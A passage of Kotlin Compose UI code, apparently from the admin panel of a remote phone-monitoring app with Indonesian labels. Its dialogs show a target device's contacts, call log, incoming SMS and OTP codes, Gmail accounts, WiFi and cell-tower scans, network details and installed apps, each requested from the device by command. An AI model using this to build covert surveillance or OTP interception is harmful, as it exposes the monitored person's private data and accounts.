                                            Text(text = "$level dBm", fontWeight = FontWeight.SemiBold, fontSize = 12.sp, color = Color(0xFF00E5FF))
                                        }
                                        Spacer(modifier = Modifier.height(4.dp))
                                        Text(text = "BSSID: $bssid • $freq", fontSize = 11.sp, color = Color.White.copy(alpha = 0.7f))
                                        if (cap.isNotBlank()) {
                                            Text(text = cap, fontSize = 10.sp, color = Color.White.copy(alpha = 0.5f), maxLines = 1)
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    Button(
                        onClick = { showWifiScanDialog = false },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 10. DIALOG DATA CELL TOWER
    if (showCellTowerDialog) {
        Dialog(onDismissRequest = { showCellTowerDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFFFF5252).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFFFF5252), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.CellTower, contentDescription = null, tint = Color(0xFFFF5252), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "BTS Seluler / Cell Tower", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${cellTowerList.size} Menara / Sel Seluler", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                        IconButton(
                            onClick = {
                                isCellTowerLoading = true
                                coroutineScope.launch {
                                    deviceRepository.requestDeviceData(adminUid, device.id, "GET_CELL_TOWER")
                                }
                            },
                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x22FFFFFF))
                        ) {
                            Icon(Icons.Outlined.Sync, contentDescription = "Refresh", tint = Color.White, modifier = Modifier.size(18.dp))
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    if (isCellTowerLoading) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            LiquidGlassLoadingContent(subMessage = "Memindai menara seluler...")
                        }
                    } else if (cellTowerList.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = "Belum ada data BTS seluler.\nTekan refresh untuk memindai.", color = Color.White.copy(alpha = 0.6f), textAlign = TextAlign.Center)
                        }
                    } else {
                        Column(modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()), verticalArrangement = Arrangement.spacedBy(8.dp)) {
                            cellTowerList.forEach { tower ->
                                val op = tower["operator"]?.toString() ?: "-"
                                val tech = tower["tech"]?.toString() ?: "Cellular"
                                val dbm = tower["dbm"]?.toString() ?: "-"
                                val ci = tower["ci"]?.toString() ?: "-1"
                                val pci = tower["pci"]?.toString() ?: "-1"
                                val tac = tower["tac"]?.toString() ?: "-1"
                                val status = tower["status"]?.toString() ?: ""

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Column {
                                        Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                                            Text(text = "$op ($tech)", fontWeight = FontWeight.Bold, fontSize = 14.sp, color = Color.White, modifier = Modifier.weight(1f))
                                            if (dbm != "-" && dbm != "0") {
                                                Text(text = "$dbm dBm", fontWeight = FontWeight.SemiBold, fontSize = 12.sp, color = Color(0xFFFF5252))
                                            }
                                        }
                                        Spacer(modifier = Modifier.height(4.dp))
                                        if (ci != "-1" || pci != "-1" || tac != "-1") {
                                            Text(text = "Cell ID: $ci • PCI: $pci • TAC: $tac", fontSize = 11.sp, color = Color.White.copy(alpha = 0.7f))
                                        }
                                        if (status.isNotBlank()) {
                                            Text(text = status, fontSize = 11.sp, color = Color.White.copy(alpha = 0.6f))
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    Button(
                        onClick = { showCellTowerDialog = false },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 11. DIALOG KONTAK
    if (showContactsDialog) {
        Dialog(onDismissRequest = { showContactsDialog = false; dataSearchQuery = "" }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFF4DD0E1).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFF4DD0E1), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.Contacts, contentDescription = null, tint = Color(0xFF4DD0E1), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Daftar Kontak", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${contactsList.size} Kontak tersinkron", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                        IconButton(
                            onClick = {
                                isContactsLoading = true
                                coroutineScope.launch {
                                    deviceRepository.requestDeviceData(adminUid, device.id, "GET_CONTACTS")
                                }
                            },
                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x22FFFFFF))
                        ) {
                            Icon(Icons.Outlined.Sync, contentDescription = "Refresh", tint = Color.White, modifier = Modifier.size(18.dp))
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(12.dp))
                            .padding(horizontal = 12.dp, vertical = 10.dp)
                    ) {
                        if (dataSearchQuery.isEmpty()) {
                            Text(text = "Cari nama atau nomor kontak...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodySmall)
                        }
                        BasicTextField(
                            value = dataSearchQuery,
                            onValueChange = { dataSearchQuery = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true
                        )
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    val filteredContacts = remember(contactsList, dataSearchQuery) {
                        if (dataSearchQuery.isBlank()) contactsList
                        else contactsList.filter {
                            it.first.contains(dataSearchQuery, ignoreCase = true) ||
                            it.second.contains(dataSearchQuery, ignoreCase = true)
                        }
                    }

                    if (isContactsLoading) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            LiquidGlassLoadingContent(subMessage = "Mengambil kontak dari perangkat...")
                        }
                    } else if (filteredContacts.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = if (contactsList.isEmpty()) "Belum ada kontak yang tersimpan" else "Kontak tidak ditemukan", color = Color.White.copy(alpha = 0.6f))
                        }
                    } else {
                        Column(
                            modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            filteredContacts.forEach { contact ->
                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Box(
                                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x25FFFFFF)),
                                            contentAlignment = Alignment.Center
                                        ) {
                                            Text(
                                                text = (contact.first.firstOrNull()?.uppercase() ?: "?"),
                                                fontWeight = FontWeight.Bold,
                                                color = Color(0xFF4DD0E1)
                                            )
                                        }
                                        Spacer(modifier = Modifier.width(12.dp))
                                        Column {
                                            Text(text = contact.first.ifBlank { "Tanpa Nama" }, fontWeight = FontWeight.SemiBold, fontSize = 13.sp, color = Color.White)
                                            Text(text = contact.second, fontSize = 11.sp, color = Color.White.copy(alpha = 0.7f))
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showContactsDialog = false; dataSearchQuery = "" },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 12. DIALOG RIWAYAT PANGGILAN
    if (showCallsDialog) {
        Dialog(onDismissRequest = { showCallsDialog = false; dataSearchQuery = "" }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFF81C784).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFF81C784), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.PhoneAndroid, contentDescription = null, tint = Color(0xFF81C784), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Riwayat Panggilan", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${callsList.size} Riwayat tersinkron", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                        IconButton(
                            onClick = {
                                isCallsLoading = true
                                coroutineScope.launch {
                                    deviceRepository.requestDeviceData(adminUid, device.id, "GET_CALLS")
                                }
                            },
                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x22FFFFFF))
                        ) {
                            Icon(Icons.Outlined.Sync, contentDescription = "Refresh", tint = Color.White, modifier = Modifier.size(18.dp))
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(12.dp))
                            .padding(horizontal = 12.dp, vertical = 10.dp)
                    ) {
                        if (dataSearchQuery.isEmpty()) {
                            Text(text = "Cari nama atau nomor telepon...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodySmall)
                        }
                        BasicTextField(
                            value = dataSearchQuery,
                            onValueChange = { dataSearchQuery = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true
                        )
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    val filteredCalls = remember(callsList, dataSearchQuery) {
                        if (dataSearchQuery.isBlank()) callsList
                        else callsList.filter {
                            (it["name"] ?: "").contains(dataSearchQuery, ignoreCase = true) ||
                            (it["number"] ?: "").contains(dataSearchQuery, ignoreCase = true)
                        }
                    }

                    if (isCallsLoading) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            LiquidGlassLoadingContent(subMessage = "Mengambil riwayat panggilan...")
                        }
                    } else if (filteredCalls.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = if (callsList.isEmpty()) "Belum ada riwayat panggilan" else "Riwayat tidak ditemukan", color = Color.White.copy(alpha = 0.6f))
                        }
                    } else {
                        Column(
                            modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            filteredCalls.forEach { call ->
                                val name = call["name"].orEmpty().ifBlank { "Tanpa Nama" }
                                val number = call["number"].orEmpty()
                                val type = call["type"].orEmpty()
                                val duration = (call["duration"]?.toLongOrNull() ?: 0L)
                                val durStr = if (duration > 0) "${duration} dtk" else "Tidak terjawab"
                                val dateTs = call["date"]?.toLongOrNull() ?: 0L
                                val dateStr = if (dateTs > 0) {
                                    java.text.SimpleDateFormat("dd/MM/yyyy HH:mm", java.util.Locale.getDefault()).format(java.util.Date(dateTs))
                                } else "-"

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Column(modifier = Modifier.weight(1f)) {
                                            Text(text = name, fontWeight = FontWeight.SemiBold, fontSize = 13.sp, color = Color.White)
                                            Spacer(modifier = Modifier.height(2.dp))
                                            Text(text = "$number • $type", fontSize = 11.sp, color = Color.White.copy(alpha = 0.7f))
                                            Text(text = "$dateStr • $durStr", fontSize = 10.sp, color = Color.White.copy(alpha = 0.5f))
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showCallsDialog = false; dataSearchQuery = "" },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 13. DIALOG PESAN MASUK (SMS / OTP)
    if (showSmsDialog) {
        Dialog(onDismissRequest = { showSmsDialog = false; dataSearchQuery = "" }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFFFFB74D).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFFFFB74D), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.Sms, contentDescription = null, tint = Color(0xFFFFB74D), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Pesan Masuk (SMS / OTP)", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${smsList.size} Pesan tersinkron", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                        IconButton(
                            onClick = {
                                isSmsLoading = true
                                coroutineScope.launch {
                                    deviceRepository.requestDeviceData(adminUid, device.id, "GET_SMS")
                                }
                            },
                            modifier = Modifier.size(36.dp).clip(CircleShape).background(Color(0x22FFFFFF))
                        ) {
                            Icon(Icons.Outlined.Sync, contentDescription = "Refresh", tint = Color.White, modifier = Modifier.size(18.dp))
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(12.dp))
                            .padding(horizontal = 12.dp, vertical = 10.dp)
                    ) {
                        if (dataSearchQuery.isEmpty()) {
                            Text(text = "Cari pengirim atau isi SMS / OTP...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodySmall)
                        }
                        BasicTextField(
                            value = dataSearchQuery,
                            onValueChange = { dataSearchQuery = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true
                        )
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    val filteredSms = remember(smsList, dataSearchQuery) {
                        if (dataSearchQuery.isBlank()) smsList
                        else smsList.filter {
                            (it["address"] ?: "").contains(dataSearchQuery, ignoreCase = true) ||
                            (it["body"] ?: "").contains(dataSearchQuery, ignoreCase = true)
                        }
                    }

                    if (isSmsLoading) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            LiquidGlassLoadingContent(subMessage = "Mengambil pesan SMS / OTP...")
                        }
                    } else if (filteredSms.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = if (smsList.isEmpty()) "Belum ada pesan SMS" else "Pesan tidak ditemukan", color = Color.White.copy(alpha = 0.6f))
                        }
                    } else {
                        Column(
                            modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            filteredSms.forEach { msg ->
                                val address = msg["address"].orEmpty().ifBlank { "Pengirim Tidak Dikenal" }
                                val body = msg["body"].orEmpty()
                                val dateTs = msg["date"]?.toLongOrNull() ?: 0L
                                val dateStr = if (dateTs > 0) {
                                    java.text.SimpleDateFormat("dd/MM/yyyy HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date(dateTs))
                                } else "-"

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Column {
                                        Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                                            Text(text = address, fontWeight = FontWeight.Bold, fontSize = 13.sp, color = Color(0xFFFFB74D), modifier = Modifier.weight(1f))
                                            Text(text = dateStr, fontSize = 10.sp, color = Color.White.copy(alpha = 0.5f))
                                        }
                                        Spacer(modifier = Modifier.height(4.dp))
                                        Text(text = body, fontSize = 12.sp, color = Color.White, style = MaterialTheme.typography.bodyMedium)
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showSmsDialog = false; dataSearchQuery = "" },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 14. DIALOG AKUN GMAIL
    if (showAccountsDialog) {
        Dialog(onDismissRequest = { showAccountsDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.7f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFFE57373).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFFE57373), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.AccountCircle, contentDescription = null, tint = Color(0xFFE57373), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Akun Terdaftar di Device", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${accountsList.size} Akun tersinkron", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    if (accountsList.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = "Belum ada akun yang terdeteksi", color = Color.White.copy(alpha = 0.6f))
                        }
                    } else {
                        Column(
                            modifier = Modifier.weight(1f).verticalScroll(rememberScrollState()),
                            verticalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            accountsList.forEach { acc ->
                                val name = acc["name"].orEmpty()
                                val type = acc["type"].orEmpty()

                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(14.dp))
                                        .background(Color(0x18FFFFFF))
                                        .border(1.dp, Color.White.copy(alpha = 0.15f), RoundedCornerShape(14.dp))
                                        .padding(12.dp)
                                ) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Icon(Icons.Outlined.Email, contentDescription = null, tint = Color(0xFFE57373), modifier = Modifier.size(20.dp))
                                        Spacer(modifier = Modifier.width(10.dp))
                                        Column {
                                            Text(text = name, fontWeight = FontWeight.SemiBold, fontSize = 13.sp, color = Color.White)
                                            Text(text = type, fontSize = 10.sp, color = Color.White.copy(alpha = 0.6f))
                                        }
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    Button(
                        onClick = { showAccountsDialog = false },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 15. DIALOG INFORMASI JARINGAN
    if (showNetworkDialog) {
        Dialog(onDismissRequest = { showNetworkDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxWidth().padding(22.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFFBA68C8).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFFBA68C8), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.SignalWifi4Bar, contentDescription = null, tint = Color(0xFFBA68C8), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Informasi Jaringan", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "Status konektivitas saat ini", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))

                    val n = networkInfo
                    if (n == null) {
                        Text(text = "Belum ada data jaringan yang tersimpan", color = Color.White.copy(alpha = 0.6f))
                    } else {
                        Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                            listOf(
                                "Tipe Jaringan" to (n["networkType"]?.toString() ?: "-"),
                                "SSID WiFi" to (n["ssid"]?.toString() ?: "-"),
                                "BSSID" to (n["bssid"]?.toString() ?: "-"),
                                "Kekuatan Sinyal" to "${n["rssi"] ?: 0} dBm",
                                "Kecepatan Tautan" to (n["linkSpeed"]?.toString() ?: "-"),
                                "IP Lokal" to (n["localIp"]?.toString() ?: "-")
                            ).forEach { (label, value) ->
                                Box(
                                    modifier = Modifier.fillMaxWidth()
                                        .clip(RoundedCornerShape(12.dp))
                                        .background(Color(0x18FFFFFF))
                                        .padding(horizontal = 14.dp, vertical = 10.dp)
                                ) {
                                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.SpaceBetween) {
                                        Text(text = label, fontSize = 12.sp, color = Color.White.copy(alpha = 0.7f))
                                        Text(text = value, fontSize = 12.sp, fontWeight = FontWeight.SemiBold, color = Color.White)
                                    }
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(18.dp))

                    Button(
                        onClick = { showNetworkDialog = false },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text(text = "Tutup", color = Color.White.copy(alpha = 0.9f))
                    }
                }
            }
        }
    }

    // 16. DIALOG DAFTAR APLIKASI
    if (showAppsDialog) {
        Dialog(onDismissRequest = { showAppsDialog = false; dataSearchQuery = "" }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(modifier = Modifier.fillMaxSize().padding(20.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                        Box(
                            modifier = Modifier.size(44.dp).clip(CircleShape)
                                .background(Color(0xFF4FC3F7).copy(alpha = 0.2f), CircleShape)
                                .border(1.5.dp, Color(0xFF4FC3F7), CircleShape),
                            contentAlignment = Alignment.Center
                        ) {
                            Icon(Icons.Outlined.Apps, contentDescription = null, tint = Color(0xFF4FC3F7), modifier = Modifier.size(24.dp))
                        }
                        Spacer(modifier = Modifier.width(12.dp))
                        Column(modifier = Modifier.weight(1f)) {
                            Text(text = "Daftar Aplikasi", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold), color = Color.White)
                            Text(text = "${appsList.size} Aplikasi terdeteksi", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f))
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    // Kategori Filter (Pengguna vs Sistem)
                    Row(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x22FFFFFF))
                            .padding(4.dp)
                    ) {
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (appCategoryFilter == "app") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { appCategoryFilter = "app" }
                                .padding(vertical = 6.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Text(text = "Aplikasi Pengguna", color = Color.White, fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
                        }
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (appCategoryFilter == "system") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { appCategoryFilter = "system" }
                                .padding(vertical = 6.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Text(text = "Aplikasi Sistem", color = Color.White, fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
                        }
                    }

                    Spacer(modifier = Modifier.height(10.dp))

                    // Search Aplikasi
                    Box(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(12.dp))
                            .background(Color(0x22FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.25f), RoundedCornerShape(12.dp))
                            .padding(horizontal = 12.dp, vertical = 10.dp)
                    ) {
                        if (dataSearchQuery.isEmpty()) {
                            Text(text = "Cari nama aplikasi atau package...", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodySmall)
                        }
                        BasicTextField(
                            value = dataSearchQuery,
                            onValueChange = { dataSearchQuery = it },
                            textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true
                        )
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    val filteredApps = remember(appsList, appCategoryFilter, dataSearchQuery) {
                        appsList.filter { app ->
                            val isSys = (app["isSystem"] as? Boolean) == true
                            val matchesCategory = if (appCategoryFilter == "app") !isSys else isSys
                            val appName = app["appName"]?.toString().orEmpty()
                            val pkg = app["packageName"]?.toString().orEmpty()
                            val matchesSearch = if (dataSearchQuery.isBlank()) true else {
                                appName.contains(dataSearchQuery, ignoreCase = true) || pkg.contains(dataSearchQuery, ignoreCase = true)
                            }
                            matchesCategory && matchesSearch
                        }
                    }

                    if (filteredApps.isEmpty()) {
                        Box(modifier = Modifier.weight(1f).fillMaxWidth(), contentAlignment = Alignment.Center) {
                            Text(text = "Tidak ada aplikasi", color = Color.White.copy(alpha = 0.6f))
                        }
                    } else {
                        Column(
